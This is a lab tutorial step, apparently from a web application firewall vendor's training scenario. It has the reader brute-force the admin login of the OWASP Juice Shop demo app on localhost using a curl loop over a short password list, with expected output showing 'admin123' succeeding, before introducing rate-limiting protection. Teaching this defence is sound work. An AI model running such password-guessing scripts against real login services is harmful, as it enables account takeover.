<!--
SPDX-FileCopyrightText: 2026 United Security Providers AG, Switzerland

SPDX-License-Identifier: GPL-3.0-only
-->

&#127919; In this step you will:

* Access the Juice Shop login
* Brute-force the login password

### Access the Juice Shop login

> &#8987; Wait until the console on the right side shows `*** Scenario ready ***` before accessing the backend (otherwise you'll see an `HTTP 502 Bad Gateway` error)!

> &#128270; Initially the backend will be accessed unprotected (not using USP Core WAAP) via node-port 30080

The Juice Shop login (which you can [access using a browser]({{TRAFFIC_HOST1_30080}}/#/login)) sends the credentials to the `/rest/user/login` endpoint. Try to log in as the Juice Shop administrator `admin@juice-sh.op` using a wrong password:

```shell
curl -s \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@juice-sh.op","password":"wrong"}' \
  http://127.0.0.1:30080/rest/user/login
```{{exec}}

<details>
<summary>expected command output</summary>

```shell
Invalid email or password.
```

</details>
<br />

The application responds with `HTTP 401 Unauthorized` (and the message `Invalid email or password.`).

### Brute-force the login password

An attacker does not know the password but can try many passwords in a short time. The following command simulates such a brute-force attack using a small password list, printing the HTTP status code of each login attempt:

```shell
for password in 123456 password qwerty letmein \
    admin admin1 admin12 admin123; do
  echo "${password}: $(curl -s -o /dev/null -w '%{http_code}' \
    -H "Content-Type: application/json" \
    -d "{\"email\":\"admin@juice-sh.op\",\"password\":\"${password}\"}" \
    http://127.0.0.1:30080/rest/user/login)"
done
```{{exec}}

<details>
<summary>expected command output</summary>

```shell
123456: 401
password: 401
qwerty: 401
letmein: 401
admin: 401
admin1: 401
admin12: 401
admin123: 200
```

</details>
<br />

After seven failed login attempts (`HTTP 401`), the attacker successfully logged in using the (weak) password `admin123` (`HTTP 200`). Nothing prevented the attacker from trying as many passwords as wanted!

Now let's see how [repeat offender protection](https://docs.united-security-providers.ch/usp-core-waap/2.2.x/configuration/rate-limiting/#repeat-offender) **provided by USP Core WAAP** slows down such attacks in the next step!
